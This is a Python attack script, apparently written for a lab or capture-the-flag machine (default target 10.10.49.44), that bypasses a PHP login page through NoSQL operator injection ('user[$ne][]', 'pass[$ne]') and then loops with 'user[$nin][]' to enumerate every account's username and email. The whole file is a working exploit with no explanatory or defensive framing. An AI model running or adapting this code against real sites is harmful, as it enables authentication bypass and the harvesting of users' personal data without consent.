import requests
import re
import sys
from requests.exceptions import (
    ConnectionError, Timeout, HTTPError, RequestException
)
from urllib.parse import unquote_plus

# Used to extract username and email from the HTML response
def extract_from_html(html, label):
    pattern = re.compile(rf"<td>\s*{re.escape(label)}\s*</td>\s*<td>\s*([^<]*)\s*</td>", re.IGNORECASE)
    data = pattern.search(html)
    return data.group(1)

# Get the information about the first user by bypassing the login screen
def get_first_user(url):
    data = [
        ("user[$ne][]", "adsin"),
        ("pass[$ne]", "abcd"),
        ("remember", "on")
    ]

    session = requests.Session()

    # Prepare request before sending
    req = requests.Request("POST", url, data=data)
    prepped = session.prepare_request(req)

    # print("Encoded body:", prepped.body)
    # print("Decoded body:", unquote_plus(prepped.body))

    try: 
        response = session.send(prepped, timeout=(5,10))
    except KeyboardInterrupt:
        # print(e)
        print("\nOperation cancelled by user (KeyboardInterrupt). Exiting.")
        sys.exit(1)

    except ConnectionError as ce:
        print("Connection failed:", ce)
        sys.exit(2)

    except Timeout as te:
        print("Request timed out:", te)
        sys.exit(3)

    except RequestException as rexc:
        # catches other requests exceptions
        print("Requests error:", rexc)
        sys.exit(4)

    except Exception as e:
        # fallback for any other unexpected exception
        print("Unexpected error:", e)
        sys.exit(5)

    # If we reach here, response may be set (even for HTTPError we kept it)
    if response is None:
        print("No response object available — request did not run.")
        sys.exit(6)

    # if response.history:
    #     for r in response.history:
    #         print("Redirected:", r.status_code, r.headers.get("Location"))


    # print("Final Response:", response.status_code)
    html = response.text

    username = extract_from_html(html=html, label="User:")
    email = extract_from_html(html=html, label="email:")
    return username, email


# Will enumerate information of other users based on the first username
def get_other_users(url, username):
    data = [
                ("user[$nin][]", f"{username}"),
                ("pass[$ne]", "abcd"),
                ("remember", "on")
            ]
    # Enumeration of users starts from here
    while True:
        for i in range(0,10):
            session = requests.Session()
            # Prepare request before sending
            req = requests.Request("POST", url, data=data)
            prepped = session.prepare_request(req)
            print("-" * 40)
            # print(f"Attempting {i+1}:")
            # print("Decoded body:", unquote_plus(prepped.body))
            response = session.send(prepped, timeout=(5,10))
            if response.history:
                for r in response.history:
                    location = r.headers.get("Location")
                    if location == "/?err=1":
                        # print("No Users Found!")
                        print("Exiting...")
                        exit()
                    # print("Redirected:", r.status_code, location)

            html = response.text
            user = extract_from_html(html=html, label="User:")
            email = extract_from_html(html=html, label="email:")
            # Print Username and Email of other users
            print(f"Username: {user}")
            print(f"Email: {email}")
            insert_index = 0
            # Find index of key pass[$ne]
            for i, (key, value) in enumerate(data):
                if key == "pass[$ne]":
                    insert_index = i
                    break
            key = 'user[$nin][]'
            value = user
            # Update value of key (user[$nin][]) (tuple) in the data dict as the new username (user)
            data.insert(insert_index, (key, value))
        # print((key, value))

# Main program starts from here
if __name__ == '__main__':
    target_ip = input("Enter Target IP: ") or "10.10.49.44"
    url = f"http://{target_ip}/login.php"
    username, email = get_first_user(url)
    # Username and Email of First User
    print(f"Username: {username}")
    print(f"Email: {email}")
    get_other_users(url, username)

# print(f"Full Name: {extract_from_html(html=html, label="Full Name:")}")
